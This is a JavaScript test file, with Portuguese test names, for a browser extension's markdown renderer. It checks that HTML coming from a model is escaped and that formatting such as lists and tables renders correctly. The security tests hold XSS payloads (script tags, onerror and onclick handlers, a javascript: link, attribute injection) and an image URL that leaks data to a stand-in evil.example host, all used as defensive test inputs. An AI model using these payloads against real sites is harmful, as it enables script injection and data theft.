import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { escapeHTML, renderMarkdown } from '../extension/shared/markdown.js';

describe('renderMarkdown — segurança', () => {
  test('escapa qualquer HTML vindo do modelo', () => {
    const html = renderMarkdown('<img src=x onerror="alert(1)"> <script>alert(2)</script> **<b>x</b>**');
    assert.doesNotMatch(html, /<img|<script|<b>/);
    assert.match(html, /&lt;img src=x onerror=&quot;alert\(1\)&quot;&gt;/);
  });

  test('não cria links nem imagens (evita vazamento de dados por URL)', () => {
    const html = renderMarkdown('[clique](javascript:alert(1)) ![img](https://evil.example/?d=segredo)');
    assert.doesNotMatch(html, /<a\s|<img|href=|src=/);
  });

  test('blocos de código são escapados', () => {
    const html = renderMarkdown('```html\n<div onclick="x()">oi</div>\n```');
    assert.match(html, /<pre><code data-lang="html">&lt;div onclick=&quot;x\(\)&quot;&gt;oi&lt;\/div&gt;<\/code><\/pre>/);
  });

  test('a linguagem do bloco de código não injeta atributos', () => {
    const html = renderMarkdown('```js"onmouseover="x\ncode\n```');
    assert.doesNotMatch(html, /<[^>]*onmouseover/, 'o atributo não pode aparecer dentro de uma tag');
    assert.doesNotMatch(html, /"onmouseover/, 'aspas não podem escapar do atributo');
  });

  test('escapeHTML', () => {
    assert.equal(escapeHTML(`<a href="x">'&'</a>`), '&lt;a href=&quot;x&quot;&gt;&#39;&amp;&#39;&lt;/a&gt;');
  });
});

describe('renderMarkdown — formatação', () => {
  test('ênfase, código inline e parágrafos', () => {
    const html = renderMarkdown('Texto **forte**, *itálico* e `x = 1`.\n\nOutro parágrafo.');
    assert.match(html, /<strong>forte<\/strong>/);
    assert.match(html, /<em>itálico<\/em>/);
    assert.match(html, /<code>x = 1<\/code>/);
    assert.equal((html.match(/<p>/g) || []).length, 2);
  });

  test('não confunde multiplicação com itálico', () => {
    assert.doesNotMatch(renderMarkdown('2 * 3 * 4 = 24'), /<em>/);
  });

  test('listas, títulos e citações', () => {
    const html = renderMarkdown('# Título\n- um\n- dois\n\n1. primeiro\n2. segundo\n\n> citação');
    assert.match(html, /<h3>Título<\/h3>/);
    assert.match(html, /<ul><li>um<\/li><li>dois<\/li><\/ul>/);
    assert.match(html, /<ol><li>primeiro<\/li><li>segundo<\/li><\/ol>/);
    assert.match(html, /<blockquote>citação<\/blockquote>/);
  });

  test('tabelas', () => {
    const html = renderMarkdown('| Processo | Espera |\n|---|---|\n| P1 | 3 |\n| P2 | 16 |');
    assert.match(html, /<table><thead><tr><th>Processo<\/th><th>Espera<\/th><\/tr><\/thead><tbody><tr><td>P1<\/td><td>3<\/td><\/tr>/);
  });

  test('entrada vazia ou nula', () => {
    assert.equal(renderMarkdown(''), '');
    assert.equal(renderMarkdown(null), '');
  });
});
